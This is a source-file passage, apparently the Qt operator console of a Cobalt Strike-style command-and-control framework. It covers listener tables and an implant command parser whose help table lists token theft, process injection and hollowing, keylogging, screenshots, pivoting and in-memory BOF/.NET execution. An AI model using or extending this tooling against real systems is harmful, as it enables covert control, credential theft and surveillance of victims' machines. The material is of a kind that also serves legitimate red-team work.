    // The graph's egress edges resolve listener names/ids from this feed;
    // re-sync so edges appear even when the listener list lands after the
    // agent list (both are fetched concurrently on connect).
    m_graphView->setListeners(listeners);
    // The agents table's Listener column resolves names from this cache;
    // re-populate so names show up even when the listener list lands
    // after the agent list (both are fetched concurrently on connect).
    if (!m_agents.isEmpty()) {
        populateAgentsTable(m_agents);
    }
}

void MainWindow::populateListenersTable(const QJsonArray &listeners)
{
    m_listenersTable->setRowCount(static_cast<int>(listeners.size()));
    int row = 0;
    for (const QJsonValue &value : listeners) {
        const QJsonObject listener = value.toObject();
        const QString id = listener.value(QStringLiteral("id")).toString();
        const bool enabled = listener.value(QStringLiteral("enabled")).toBool();
        const bool smb = listener.value(QStringLiteral("kind")).toString() ==
                         QLatin1String("smb");

        auto *nameItem = new QTableWidgetItem(listener.value(QStringLiteral("name")).toString());
        nameItem->setData(Qt::UserRole, id);
        // The full record rides along so Edit/Toggle/Generate need no extra fetch.
        nameItem->setData(Qt::UserRole + 1, QVariant::fromValue(listener));
        m_listenersTable->setItem(row, 0, nameItem);
        m_listenersTable->setItem(
            row, 1, new QTableWidgetItem(smb
                ? listener.value(QStringLiteral("pipe_path")).toString()
                : listener.value(QStringLiteral("host")).toString()));
        m_listenersTable->setItem(
            row, 2, new QTableWidgetItem(smb
                ? QStringLiteral("-")
                : QString::number(listener.value(QStringLiteral("port")).toInt())));
        const QString kind = listener.value(QStringLiteral("kind")).toString(QStringLiteral("http"));
        auto *kindItem = new QTableWidgetItem(kind);
        if (kind == QStringLiteral("dns")) {
            kindItem->setToolTip(QStringLiteral("DNS beacon: chunked TXT queries "
                                                "over UDP on the port above"));
        } else if (kind == QStringLiteral("tcp")) {
            kindItem->setToolTip(QStringLiteral("Raw TCP: bare Halite frames on the "
                                                "port above, no HTTP framing"));
        }
        m_listenersTable->setItem(row, 3, kindItem);
        m_listenersTable->setItem(
            row, 4, new QTableWidgetItem(listener.value(QStringLiteral("domain")).toString()));
        m_listenersTable->setItem(
            row, 5, new QTableWidgetItem(QString::number(listener.value(QStringLiteral("sleep")).toInt())));
        m_listenersTable->setItem(
            row, 6, new QTableWidgetItem(QString::number(listener.value(QStringLiteral("jitter")).toInt())));
        m_listenersTable->setItem(row, 7, new QTableWidgetItem(enabled ? QStringLiteral("yes")
                                                                       : QStringLiteral("no")));

        auto *socketItem = new QTableWidgetItem;
        if (!enabled) {
            socketItem->setText(QStringLiteral("off"));
        } else if (listener.value(QStringLiteral("listening")).toBool()) {
            socketItem->setText(QStringLiteral("up"));
        } else {
            const QString bindError = listener.value(QStringLiteral("bind_error")).toString();
            socketItem->setText(bindError.isEmpty() ? QStringLiteral("down")
                                                    : QStringLiteral("bind error"));
            if (!bindError.isEmpty()) {
                socketItem->setToolTip(bindError);
            }
        }
        m_listenersTable->setItem(row, 8, socketItem);
        m_listenersTable->setItem(
            row, 9, new QTableWidgetItem(QString::number(listener.value(QStringLiteral("agent_count")).toInt())));
        m_listenersTable->setItem(
            row, 10, new QTableWidgetItem(QString::number(listener.value(QStringLiteral("payload_count")).toInt())));
        m_listenersTable->setItem(
            row, 11, new QTableWidgetItem(listener.value(QStringLiteral("created_at")).toString()));
        row++;
    }

    // Restore the selection across refreshes.
    if (!m_selectedListenerId.isEmpty()) {
        for (int r = 0; r < m_listenersTable->rowCount(); r++) {
            if (m_listenersTable->item(r, 0) &&
                m_listenersTable->item(r, 0)->data(Qt::UserRole).toString() ==
                    m_selectedListenerId) {
                m_listenersTable->setCurrentCell(r, 0);
                break;
            }
        }
    }
}

void MainWindow::onListenerRowChanged(int row, int)
{
    if (row < 0) {
        return;
    }
    QTableWidgetItem *item = m_listenersTable->item(row, 0);
    if (!item) {
        return;
    }
    const QString id = item->data(Qt::UserRole).toString();
    const QJsonObject listener = item->data(Qt::UserRole + 1).toJsonObject();
    if (id == m_selectedListenerId) {
        // Selection re-applied by a refresh: the row's record may still
        // have moved (another client toggled the kill switch), so the
        // Enable/Disable button is re-synced from it instead of keeping
        // the opposite of the actual state (audit §3.2).
        m_toggleListenerButton->setText(
            listener.value(QStringLiteral("enabled")).toBool()
                ? QStringLiteral("Disable")
                : QStringLiteral("Enable"));
        return;
    }
    m_selectedListenerId = id;
    m_toggleListenerButton->setText(listener.value(QStringLiteral("enabled")).toBool()
                                        ? QStringLiteral("Disable")
                                        : QStringLiteral("Enable"));
}

// The tracked selection (m_selectedListenerId), NOT the table's current
// row: after a deletion the table can still show the dead row until the
// refresh lands, and Edit/Toggle/Generate/Delete must not keep operating
// on it (audit §3.4). The record resolves from the cached list rows.
QString MainWindow::selectedListenerId() const
{
    return m_selectedListenerId;
}

QJsonObject MainWindow::selectedListener() const
{
    if (m_selectedListenerId.isEmpty()) {
        return {};
    }
    for (const QJsonValue &value : m_listeners) {
        const QJsonObject listener = value.toObject();
        if (listener.value(QStringLiteral("id")).toString() == m_selectedListenerId) {
            return listener;
        }
    }
    return {};
}

void MainWindow::addListener()
{
    if (!requireConnection(statusMessageSink(), m_api.isConfigured())) {
        return;
    }
    ListenerDialog dialog(this, m_bindAddresses);
    if (dialog.exec() == QDialog::Accepted) {
        const QJsonObject fields = dialog.fields();
        // Creation-time "enabled" workaround (audit §6.13): remember the
        // intent; the listenerCreated handler issues the disabling PATCH
        // when the server's create path lands the row enabled.
        m_pendingListenerDisabled =
            fields.contains(QStringLiteral("enabled")) &&
            !fields.value(QStringLiteral("enabled")).toBool();
        m_api.createListener(fields);
    }
}

void MainWindow::editListener()
{
    const QJsonObject listener = selectedListener();
    if (!requireSelection(statusMessageSink(), !listener.isEmpty(),
                          QStringLiteral("a listener"))) {
        return;
    }
    ListenerDialog dialog(this, m_bindAddresses);
    dialog.setListener(listener);
    if (dialog.exec() == QDialog::Accepted) {
        m_api.patchListener(listener.value(QStringLiteral("id")).toString(), dialog.fields());
    }
}

void MainWindow::toggleListener()
{
    const QJsonObject listener = selectedListener();
    const QString id = listener.value(QStringLiteral("id")).toString();
    if (!requireSelection(statusMessageSink(), !id.isEmpty(),
                          QStringLiteral("a listener"))) {
        return;
    }
    // Kill switch: the server closes the socket and rejects check-ins while
    // the row stays, so agents fall back to the main-port bypass.
    QJsonObject fields;
    fields.insert(QStringLiteral("enabled"), !listener.value(QStringLiteral("enabled")).toBool());
    m_api.patchListener(id, fields);
}

void MainWindow::deleteListener()
{
    const QString id = selectedListenerId();
    if (!requireSelection(statusMessageSink(), !id.isEmpty(),
                          QStringLiteral("a listener"))) {
        return;
    }
    if (confirmDestructive(
            this, QStringLiteral("Delete listener"),
            QStringLiteral("Delete listener %1? Its socket closes; attributed "
                           "agents and payloads keep working via the main port.")
                .arg(id))) {
        m_api.deleteListener(id);
    }
}

// -------------------------------------------------------------------- tasks
//
// Commands are typed into the command bar (Cobalt Strike beacon style) and
// map onto the implant's task types. Local commands (help/clear/history)
// never reach the server.

namespace {

struct CommandSpec {
    const char *name;        // first word of the row; drives Tab completion
    const char *usage;       // syntax, help table's left column
    const char *description; // help table's right column; \n = hard line break
};

// One row per invocable form: sub-commands (timeloop list, token
// restore, ...) get their own row sharing the parent's name, so the
// help renderer can align every description in a single column right
// of the widest syntax line instead of hand-padding each one.
const CommandSpec commandSpecs[] = {
    {"help", "help", "show this help"},
    {"clear", "clear", "clear the console"},
    {"history", "history", "show command history"},
    {"timeloop", "timeloop <count> <interval_sec> <command...>",
     "repeat <command> <count> times, <interval_sec> seconds apart "
     "(0 = burst the whole queue). Any command works as the body; "
     "each iteration's result is prefixed [loop i/N]. The loop runs "
     "server-side, so it survives a console switch or client restart."},
    {"timeloop", "timeloop list", "show this implant's loops"},
    {"timeloop", "timeloop stop <id>",
     "stop further iterations (queued ones still run)"},
    {"sysinfo", "sysinfo | info", "operating system info"},
    {"shell", "shell <command>", "run a cmd.exe command"},
    {"powershell", "powershell <script>", "run a PowerShell command"},
    {"exec", "exec <path> [args...]", "execute a program"},
    {"ls", "ls [path] | dir [path]", "list a directory (default: cwd)"},
    {"cat", "cat <path> | type <path>", "show a file"},
    {"download", "download <path>", "download a file (base64 result)"},
    {"upload", "upload [--hidden] [--no-overwrite] <local> <remote>",
     "upload a local file (base64); --no-overwrite keeps an existing "
     "remote file intact (default: overwrite)"},
    {"del", "del <path>", "delete a file or empty dir"},
    {"cd", "cd <path>", "change the implant's directory"},
    {"ps", "ps", "process list"},
    {"privs", "privs", "current privileges"},
    {"screenshot", "screenshot", "virtual-desktop screenshot"},
    {"spawn", "spawn <path> [args...]", "spawn a process"},
    {"spawnas", "spawnas <pid> [path] [args...]",
     "spawn with a token (from pid); no path = the implant's default"},
    {"token", "token steal [pid] [label]",
     "steal a process token into the implant's vault (no pid = the "
     "implant's own; a numeric first arg is a pid, anything else a "
     "label)"},
    {"token", "token impersonate <slot>", "impersonate a vaulted token"},
    {"token", "token restore",
     "revert to the implant's own token (rev2self)"},
    {"token", "token list", "list the vault's slots"},
    {"sleep", "sleep <seconds> [jitter%]", "change beacon sleep/jitter"},
    {"kill", "kill", "exit the implant"},
    {"killproc", "killproc <pid>", "force-terminate a process by PID"},
    {"inject", "inject <method> <pid> <src>",
     "inject a 'bin' blob; src: payload id or local file. methods:\n"
     "  createremotethread - CreateRemoteThread\n"
     "  apc - QueueUserAPC on a target thread\n"
     "  processhollowing - suspended clone of PID's image, hollowed + "
     "resumed\n"
     "  threadhijack - suspend a thread, run the blob there, restore "
     "its context"},
    {"keylog", "keylog start|stop|flush [interval]",
     "keystroke capture. start: begin capture (optional interval: "
     "auto-flush every N seconds); flush: keys seen since the last "
     "report; stop: full buffer, capture ends"},
    {"pivot", "pivot tcp <port> [bind] | pivot smb <local-pipe> [--allow-all]",
     "beacon->beacon pivot: TCP listens on <port> (optional bind address, "
     "default 127.0.0.1); SMB creates a local named pipe. Point the matching "
     "transport implant at the parent endpoint"},
    {"bof", "bof <name-or-id> [args...]",
     "run a stored BOF (COFF object file) in the implant; manage "
     "objects in the BOFs tab; Tab completes stored names"},
    {"dotnet", "dotnet inline|subproc <name[@version]-or-id> [args...]",
     "run a stored .NET executable on the implant. inline hosts .NET "
     "Framework 4.x assemblies in the implant process (mscoree); "
     "subproc spawns the executable as a normal process. Manage files "
     "in the Dotnet tab; Tab completes modes/names"},
};

// Word-wrap one line of text to at most `width` columns, appending the
// wrapped lines to `out`. Words longer than `width` are hard-split so
// no output line overflows. A manual leading indent is preserved and
// carried onto every wrapped line. Backs the help table's description
// column.
static void wrapText(const QString &text, int width, QStringList &out)
{
    int indentLen = 0;
    while (indentLen < text.size() && text.at(indentLen) == QLatin1Char(' ')) {
        indentLen++;
    }
    const QString indent(indentLen, QLatin1Char(' '));
    QString line;
    const auto words =
        text.mid(indentLen).split(QLatin1Char(' '), Qt::SkipEmptyParts);
    for (const QString &word : words) {
        if (line.isEmpty()) {
            line = word;
        } else if (line.size() + 1 + word.size() <= width) {
            line += QLatin1Char(' ') + word;
        } else {
            out.append(indent + line);
            line = word;
        }
        while (line.size() > width) {
            out.append(indent + line.left(width));
            line = line.mid(width);
        }
    }
    out.append(indent + line);
}

// Longest common prefix (compared case-insensitively) of a non-empty
// candidate list - backs the command bar's Tab completion.
static QString longestCommonPrefix(const QStringList &matches)
{
    QString common = matches.first();
    for (const QString &match : matches) {
        int len = 0;
        const int maxLen = qMin(common.size(), match.size());
        while (len < maxLen &&
               common.at(len).toLower() == match.at(len).toLower()) {
            len++;
        }
        common.truncate(len);
    }
    return common;
}

} // namespace

// The command bar's `help` table as plain text: two columns — syntax on
// the left, description on the right. Every description shares one
// column — two spaces right of the widest syntax line — and
// word-wraps at kDescWidth; continuation lines align under the first
// description character. The Docs menu's Command reference topic
// renders this same text, so the dialog and the command cannot drift.
QString MainWindow::commandReferenceText()
{
    int usageWidth = 0;
    for (const auto &row : commandSpecs) {
        usageWidth = qMax(usageWidth,
                          int(QString::fromLatin1(row.usage).size()));
    }
    const int gutter = usageWidth + 2;
    constexpr int kDescWidth = 58;
    QString help = QStringLiteral("commands (type into the bar, results land in "
                                  "the console):\n");
    // Continuation lines line up under the first description
    // character: the row's own two-space indent plus the gutter.
    const QString indent(gutter + 2, QLatin1Char(' '));
    for (const auto &row : commandSpecs) {
        const QString usage = QString::fromLatin1(row.usage);
        const QString desc = QString::fromLatin1(row.description);
        if (desc.isEmpty()) {
            help += QStringLiteral("  %1\n").arg(usage);
            continue;
        }
        QStringList descLines;
        for (const QString &hard : desc.split(QLatin1Char('\n'))) {
            wrapText(hard, kDescWidth, descLines);
        }
        help += QStringLiteral("  %1%2\n")
                    .arg(usage.leftJustified(gutter), descLines.first());
        descLines.removeFirst(); // the indented remainder below
        for (const QString &line : descLines) {
            help += indent + line + QLatin1Char('\n');
        }
    }
    return help.trimmed();
}

void MainWindow::updateCommandPrompt()
{
    const QString name =
        m_selectedAgentName.isEmpty() ? m_selectedAgentId : m_selectedAgentName;
    QString prompt = QStringLiteral("BEACON %1").arg(name);
    if (!m_commandCwd.isEmpty()) {
        prompt += QStringLiteral(" %1").arg(m_commandCwd);
    }
    // Pivot attribution (docs/protocol.md "Pivoting"): a relayed implant
    // shows who its parent is in the prompt too. Resolved against the
    // cached agent rows; a stale cache falls back to the raw parent id.
    const QJsonValue parentId =
        m_selectedAgentJson.value(QStringLiteral("parent_agent_id"));
    if (!parentId.isNull() && !parentId.isUndefined()) {
        const QString parentIdStr = parentId.toString();
        QString label = parentIdStr;
        for (const QJsonValue &value : m_agents) {
            const QJsonObject agent = value.toObject();
            if (agent.value(QStringLiteral("id")).toString() != parentIdStr) {
                continue;
            }
            const QString hostname =
                agent.value(QStringLiteral("hostname")).toString();
            label = hostname.isEmpty()
                        ? agent.value(QStringLiteral("name")).toString()
                        : hostname;
            break;
        }
        prompt += QStringLiteral(" [via %1]").arg(label);
    }
    m_commandPrompt->setText(prompt + QStringLiteral(" >"));
}

// Whitespace splitter with single/double quote support and backslash
// escapes inside quotes, for commands that take a program path plus an
// argument list (exec/spawn/spawnas/upload). *ok* (when given) reports
// an unterminated quote: the old tokenizer silently accepted one, so a
// malformed command line produced different arguments without a local
// error (audit §6.4). \" and \\ are the escapes; a quote inside a quoted
// token is written \" (quoteCommand below does this for generated
// lines).
QStringList MainWindow::tokenizeArgs(const QString &text, bool *ok)
{
    QStringList tokens;
    QString current;
    bool inToken = false;
    QChar quote;
    bool terminated = true;
    bool escaped = false;
    for (const QChar ch : text) {
        if (!quote.isNull()) {
            if (escaped) {
                current.append(ch);
                escaped = false;
            } else if (ch == QChar::fromLatin1('\\')) {
                escaped = true;
            } else if (ch == quote) {
                quote = QChar();
            } else {
                current.append(ch);
            }
        } else if (ch == '\'' || ch == '"') {
            quote = ch;
            inToken = true;
        } else if (ch == QLatin1Char(' ') || ch == QLatin1Char('\t')) {
            if (inToken) {
                tokens.append(current);
                current.clear();
                inToken = false;
            }
        } else {
            current.append(ch);
            inToken = true;
        }
    }
    if (inToken) {
        tokens.append(current);
    }
    if (!quote.isNull()) {
        terminated = false; // the last quote never closed
    }
    if (ok) {
        *ok = terminated;
    }
    return tokens;
}

// Quotes one path/name for a generated command line: wrapped in double
// quotes with embedded quotes/backslashes escaped the way tokenizeArgs
// reads them back. Generated `upload` lines used to splice raw local
// paths into quotes, so a name containing a quote character corrupted
// the whole command (audit §6.4/§6.12).
QString MainWindow::quoteCommand(const QString &text)
{
    QString escaped;
    escaped.reserve(text.size() + 2);
    escaped += QLatin1Char('"');
    for (const QChar ch : text) {
        if (ch == QLatin1Char('"') || ch == QLatin1Char('\\')) {
            escaped += QLatin1Char('\\');
        }
        escaped += ch;
    }
    escaped += QLatin1Char('"');
    return escaped;
}

void MainWindow::runCommand()
{
    const QString line = m_commandEdit->text().trimmed();
    m_commandEdit->clear();
    if (line.isEmpty()) {
        return;
    }
    runCommandLine(line);
}

// Parses and dispatches one command line. The typed bar, the quick
// actions and the viewer signals share this path, so history, the
// per-implant log echo, dispatch matching and result rendering behave
// identically. *agentId* empty means the currently selected implant;
// viewer signals pass the implant they were invoked FOR explicitly so a
// selection change mid-flight cannot retarget the command (audit §3.3).
void MainWindow::runCommandLine(const QString &line, const QString &agentId)
{
    runCommandLineImpl(line, agentId.isEmpty() ? selectedAgentId() : agentId);
}

void MainWindow::runCommandLineImpl(const QString &line, const QString &agentId)
{
    // History (audit §7.4): EVERY command that goes out through here is
    // recorded — typed, quick action or viewer action — so any of them
    // can be recalled with the up-arrow. The history used to be added
    // only on the typed path, and quick actions bypassed it.
    m_commandHistory.prepend(line);
    while (m_commandHistory.size() > 200) {
        m_commandHistory.removeLast();
    }
    m_historyPos = -1;

    auto say = [this, agentId](const QString &text) {
        if (agentId.isEmpty()) {
            appendConsole(text);
        } else {
            appendAgentLog(agentId, text);
        }
    };

    say(QStringLiteral("> %1").arg(line));

    const int space = line.indexOf(QLatin1Char(' '));
    const QString cmd =
        (space < 0 ? line : line.left(space)).toLower();
    const QString rest = space < 0 ? QString() : line.mid(space + 1).trimmed();

    // ---- local commands
    if (cmd == QLatin1String("help")) {
        // The shared two-column table (commandReferenceText below) —
        // the Docs menu's Command reference topic renders the same text.
        say(commandReferenceText());
        return;
    }
    if (cmd == QLatin1String("clear")) {
        // Clears the log currently on screen, not just the widget.
        if (agentId.isEmpty()) {
            m_generalLog.clear();
        } else {
            m_agentLogs[agentId].clear();
        }
        renderConsole();
        return;
    }
    if (cmd == QLatin1String("history")) {
        QString hist;
        for (int i = 0; i < m_commandHistory.size(); ++i) {
            hist += QStringLiteral("  %1  %2\n")
                        .arg(i + 1, 3)
                        .arg(m_commandHistory.at(i));
        }
        say(hist.trimmed().isEmpty() ? QStringLiteral("  (no history)")
                                     : hist.trimmed());
        return;
    }

    if (agentId.isEmpty()) {
        say(QStringLiteral("select an agent first"));
        return;
    }

    // ---- timeloop wrapper (docs/protocol.md "TimeLoop"): repeats an
    // inner command. Not a task type itself, so it is peeled off here;
    // its inner command goes through the shared parser below.
    if (cmd == QLatin1String("timeloop")) {
        runTimeloop(rest, agentId);
        return;
    }

    // ---- map the command onto an implant task
    QString type;
    QJsonObject args;
    parseCommand(line, agentId, type, args);
    if (type.isEmpty()) {
        return; // usage error already said into the log
    }

    // Remember the dispatch so the server's task events for it (created /
    // dispatched / complete) are recognised and render beacon-style. The
    // entry starts un-identified (taskId 0); the creation reply/
    // announcement stamps it with the task's id, and completion matching
    // prefers that exact id over the loose (agent, type, args) comparison
    // (audit §2.2). A failed creation rolls the entry back
    // (taskCreateFailed). The queue is deep enough that normal burst
    // usage never silently drops an in-flight command.
    ConsoleDispatch dispatch;
    dispatch.agentId = agentId;
    dispatch.type = type;
    dispatch.args = args;
    m_consoleDispatches.append(dispatch);
    while (m_consoleDispatches.size() > 256) {
        m_consoleDispatches.removeFirst();
    }
    m_api.createTask(agentId, type, args);
}

// A single-path command's argument: the raw remainder, with one pair of
// surrounding quotes stripped when the WHOLE remainder is a single
// quoted token. The old code shipped the raw remainder verbatim, so a
// typed `cat "C:\my file.txt"` sent the literal quote characters to the
// implant while `exec` (tokenized) stripped them (audit §6.11).
static QString singlePathArg(const QString &rest)
{
    QString text = rest.trimmed();
    if (text.size() >= 2) {
        const QChar quote = text.at(0);
        if ((quote == QLatin1Char('"') || quote == QLatin1Char('\'')) &&
            text.endsWith(quote)) {
            const QString inner = text.mid(1, text.size() - 2);
            if (!inner.contains(quote)) {
                return inner;
            }
        }
    }
    return text;
}

// Reads a local file with checked errors (audit §5.2): open failures AND
// mid-read failures are reported. The old readAll() paths ignored
// QFile::error() and could ship a partial or empty blob as a valid
// upload/inject source.
static bool readFileChecked(const QString &path, QByteArray *out,
                            QString *error)
{
    QFile file{path};
    if (!file.open(QIODevice::ReadOnly)) {
        *error = QStringLiteral("could not read %1: %2")
                     .arg(path, file.errorString());
        return false;
    }
    *out = file.readAll();
    if (file.error() != QFile::NoError) {
        *error = QStringLiteral("could not read %1: %2")
                     .arg(path, file.errorString());
        file.close();
        return false;
    }
    file.close();
    return true;
}

// Maps one command line onto a task (type + args) — shared by
// runCommandLine and the `timeloop` wrapper. *type* stays empty on a
// usage error (the message is said into *agentId*'s log). The bodies are
// the old inline chain from runCommandLine, unchanged apart from the
// bare-bof recursion.
//
// TRANSACTIONAL (audit §2.1): every branch builds the task in the
// locals below and the out-params are assigned ONLY after the whole
// command validated. An error return therefore can never leave a
// partial type/args behind for the caller to dispatch — the old code
// set *type* (and half the args) before its usage checks, so e.g.
// `keylog start 0` printed an error AND created a default keylog task.
void MainWindow::parseCommand(const QString &line, const QString &agentId,
                              QString &type, QJsonObject &args)
{
    auto say = [this, agentId](const QString &text) {
        if (agentId.isEmpty()) {
            appendConsole(text);
        } else {
            appendAgentLog(agentId, text);
        }
    };

    // PID/interval-style numeric argument: positive, within the u32
    // range the wire encodes (the server's to_u32! wraps on overflow
    // instead of rejecting — audit §6.5).
    auto parseU32 = [](const QString &text, qint64 *out) -> bool {
        bool ok = false;
        const qint64 value = text.toLongLong(&ok);
        if (!ok || value < 1 || value > 4294967295LL) {
            return false;
        }
        *out = value;
        return true;
    };

    // Tokenize with unterminated-quote detection (audit §6.4): the old
    // tokenizer silently accepted a dangling quote, so a malformed
    // command line produced different arguments without a local error.
    auto checkedTokens = [&say](const QString &rest) -> QStringList {
        bool ok = true;
        const QStringList tokens = tokenizeArgs(rest, &ok);
        if (!ok) {
            say(QStringLiteral("unterminated quote in command line"));
        }
        return tokens;
    };

    QString outType;
    QJsonObject outArgs;

    const int space = line.indexOf(QLatin1Char(' '));
    const QString cmd =
        (space < 0 ? line : line.left(space)).toLower();
    const QString rest = space < 0 ? QString() : line.mid(space + 1).trimmed();

    if (cmd == QLatin1String("sysinfo") || cmd == QLatin1String("info")) {
        outType = QStringLiteral("sysinfo");
    } else if (cmd == QLatin1String("shell") || cmd == QLatin1String("powershell")) {
        if (rest.isEmpty()) {
            say(QStringLiteral("usage: %1 <command>").arg(cmd));
            return;
        }
        outType = cmd;
        outArgs.insert(QStringLiteral("command"), rest);
    } else if (cmd == QLatin1String("exec") || cmd == QLatin1String("spawn")) {
        const QStringList tokens = checkedTokens(rest);
        if (tokens.isEmpty()) {
            say(QStringLiteral("usage: %1 <path> [args...]").arg(cmd));
            return;
        }
        outType = cmd;
        outArgs.insert(QStringLiteral("path"), tokens.first());
        QJsonArray argList;
        for (int i = 1; i < tokens.size(); ++i) {
            argList.append(tokens.at(i));
        }
        outArgs.insert(QStringLiteral("args"), argList);
    } else if (cmd == QLatin1String("spawnas")) {
        const QStringList tokens = checkedTokens(rest);
        // `spawnas <pid>` with no path is a documented form (the server
        // defaults the path), so the pid alone is valid.
        qint64 pid = 0;
        if (tokens.isEmpty() || !parseU32(tokens.first(), &pid)) {
            say(QStringLiteral("usage: spawnas <pid> [path] [args...] — "
                               "pid: 1-%1").arg(4294967295LL));
            return;
        }
        if (tokens.size() == 1) {
            outType = QStringLiteral("spawnas");
            outArgs.insert(QStringLiteral("pid"), pid);
            type = outType;
            args = outArgs;
            return;
        }
        outType = QStringLiteral("spawnas");
        outArgs.insert(QStringLiteral("pid"), pid);
        outArgs.insert(QStringLiteral("path"), tokens.at(1));
        QJsonArray argList;
        for (int i = 2; i < tokens.size(); ++i) {
            argList.append(tokens.at(i));
        }
        outArgs.insert(QStringLiteral("args"), argList);
    } else if (cmd == QLatin1String("token")) {
        // Token vault (docs/protocol.md "Token vault"): the subcommand is
        // the task's action; steal's optional pid/label and impersonate's
        // 1-based slot map onto the server-validated args (routes.cr
        // validate_token_args).
        const QStringList tokens = checkedTokens(rest);
        if (tokens.isEmpty()) {
            say(QStringLiteral("usage: token steal [pid] [label] | token "
                              "impersonate <slot> | token restore | token list"));
            return;
        }
        const QString sub = tokens.first().toLower();
        if (sub != QLatin1String("steal") && sub != QLatin1String("impersonate") &&
            sub != QLatin1String("restore") && sub != QLatin1String("list")) {
            say(QStringLiteral("usage: token steal [pid] [label] | token "
                              "impersonate <slot> | token restore | token list"));
            return;
        }
        QString tokenType = QStringLiteral("token");
        QJsonObject tokenArgs;
        tokenArgs.insert(QStringLiteral("action"), sub);
        if (sub == QLatin1String("steal")) {
            // A numeric first arg is a pid — and MUST be a valid one
            // ("token steal 0" used to fall through as a LABEL and steal
            // the implant's own token, audit §6.5); anything else is the
            // label.
            const QString first = tokens.value(1);
            if (!first.isEmpty()) {
                bool numeric = true;
                for (const QChar ch : first) {
                    numeric = numeric && ch.isDigit();
                }
                if (numeric) {
                    qint64 pid = 0;
                    if (!parseU32(first, &pid)) {
                        say(QStringLiteral("token steal: pid must be 1-%1")
                                .arg(4294967295LL));
                        return;
                    }
                    tokenArgs.insert(QStringLiteral("pid"), pid);
                    if (tokens.size() > 2) {
                        tokenArgs.insert(QStringLiteral("label"),
                                          tokens.mid(2).join(QLatin1Char(' ')));
                    }
                } else {
                    tokenArgs.insert(QStringLiteral("label"),
                                      tokens.mid(1).join(QLatin1Char(' ')));
                }
            }
        } else if (sub == QLatin1String("impersonate")) {
            bool ok = false;
            const qint64 slot = tokens.value(1).toLongLong(&ok);
            if (tokens.size() != 2 || !ok || slot < 1 || slot > 16) {
                say(QStringLiteral("usage: token impersonate <slot> (1-16) — "
                                  "token list shows the slots"));
                return;
            }
            tokenArgs.insert(QStringLiteral("slot"), slot);
        }
        outType = tokenType;
        outArgs = tokenArgs;
    } else if (cmd == QLatin1String("ls") || cmd == QLatin1String("dir")) {
        outType = QStringLiteral("dir");
        outArgs.insert(QStringLiteral("path"), singlePathArg(rest)); // empty = cwd
    } else if (cmd == QLatin1String("cat") || cmd == QLatin1String("type")) {
        if (rest.isEmpty()) {
            say(QStringLiteral("usage: %1 <path>").arg(cmd));
            return;
        }
        outType = QStringLiteral("type");
        outArgs.insert(QStringLiteral("path"), singlePathArg(rest));
    } else if (cmd == QLatin1String("download")) {
        if (rest.isEmpty()) {
            say(QStringLiteral("usage: download <path>"));
            return;
        }
        outType = QStringLiteral("download");
        outArgs.insert(QStringLiteral("path"), singlePathArg(rest));
    } else if (cmd == QLatin1String("upload")) {
        QStringList tokens = checkedTokens(rest);
        bool hidden = false;
        bool overwrite = true;
        while (!tokens.isEmpty() &&
               (tokens.first() == QLatin1String("--hidden") ||
                tokens.first() == QLatin1String("--no-overwrite"))) {
            if (tokens.first() == QLatin1String("--hidden")) {
                hidden = true; // mark the written file hidden on the implant
            } else {
                overwrite = false; // keep an existing remote file intact
            }
            tokens.removeFirst();
        }
        if (tokens.size() < 2) {
            say(QStringLiteral("usage: upload [--hidden] [--no-overwrite] "
                               "<local-file> <remote-path>"));
            return;
        }
        // Read with an error check: a failed/partial read used to ride a
        // success upload (audit §5.2).
        QFile local(tokens.first());
        QByteArray raw;
        QString readError;
        if (!readFileChecked(tokens.first(), &raw, &readError)) {
            say(readError);
            return;
        }
        outType = QStringLiteral("upload");
        outArgs.insert(QStringLiteral("path"), tokens.at(1));
        outArgs.insert(QStringLiteral("data_b64"), QString::fromLatin1(raw.toBase64()));
        outArgs.insert(QStringLiteral("overwrite"), overwrite);
        if (hidden) {
            outArgs.insert(QStringLiteral("hidden"), true);
        }
    } else if (cmd == QLatin1String("del")) {
        if (rest.isEmpty()) {
            say(QStringLiteral("usage: del <path>"));
            return;
        }
        // Dedicated task type: DeleteFileA (empty directories fall back
        // to RemoveDirectoryA); hidden/read-only attributes are cleared
        // first. The Files tab's right-click routes here too.
        outType = QStringLiteral("del");
        outArgs.insert(QStringLiteral("path"), singlePathArg(rest));
    } else if (cmd == QLatin1String("cd")) {
        if (rest.isEmpty()) {
            say(QStringLiteral("usage: cd <path>"));
            return;
        }
        outType = QStringLiteral("cd");
        outArgs.insert(QStringLiteral("path"), singlePathArg(rest));
    } else if (cmd == QLatin1String("ps") || cmd == QLatin1String("privs")) {
        outType = cmd;
    } else if (cmd == QLatin1String("screenshot")) {
        outType = QStringLiteral("screenshot");
        outArgs.insert(QStringLiteral("format"), QStringLiteral("jpeg"));
        outArgs.insert(QStringLiteral("quality"), 75);
    } else if (cmd == QLatin1String("sleep")) {
        const QStringList tokens = checkedTokens(rest);
        // Strict grammar (audit §6.5): exactly one or two tokens, both
        // in range — the old parser accepted negatives, jitter above
        // 100 and silently ignored extra tokens.
        if (tokens.isEmpty() || tokens.size() > 2) {
            say(QStringLiteral("usage: sleep <seconds> [jitter%]"));
            return;
        }
        qint64 seconds = 0;
        if (!parseU32(tokens.first(), &seconds)) {
            say(QStringLiteral("usage: sleep <seconds> [jitter%] — "
                               "seconds: 1-%1").arg(4294967295LL));
            return;
        }
        qint64 jitter = 20;
        if (tokens.size() == 2) {
            bool ok = false;
            jitter = tokens.at(1).toLongLong(&ok);
            if (!ok || jitter < 0 || jitter > 100) {
                say(QStringLiteral("jitter must be a number (0-100)"));
                return;
            }
        }
        outType = QStringLiteral("sleep");
        outArgs.insert(QStringLiteral("seconds"), seconds);
        outArgs.insert(QStringLiteral("jitter"), jitter);
    } else if (cmd == QLatin1String("kill")) {
        outType = QStringLiteral("kill");
    } else if (cmd == QLatin1String("killproc")) {
        const QStringList tokens = checkedTokens(rest);
        qint64 pid = 0;
        if (tokens.size() != 1 || !parseU32(tokens.first(), &pid)) {
            say(QStringLiteral("usage: killproc <pid> — pid: 1-%1")
                    .arg(4294967295LL));
            return;
        }
        // Dedicated task type: the implant force-terminates the pid via
        // the WinAPI (OpenProcess + TerminateProcess) — no shell detour.
        outType = QStringLiteral("killproc");
        outArgs.insert(QStringLiteral("pid"), pid);
    } else if (cmd == QLatin1String("inject")) {
        const QStringList tokens = checkedTokens(rest);
        bool ok = false;
        if (tokens.size() != 3) {
            say(QStringLiteral("usage: inject <method> <pid> <payload_id|file>"));
            return;
        }
        // Methods the server accepts for inject tasks (mirrors
        // INJECT_METHODS in models.cr).
        static const QStringList kInjectMethods = {
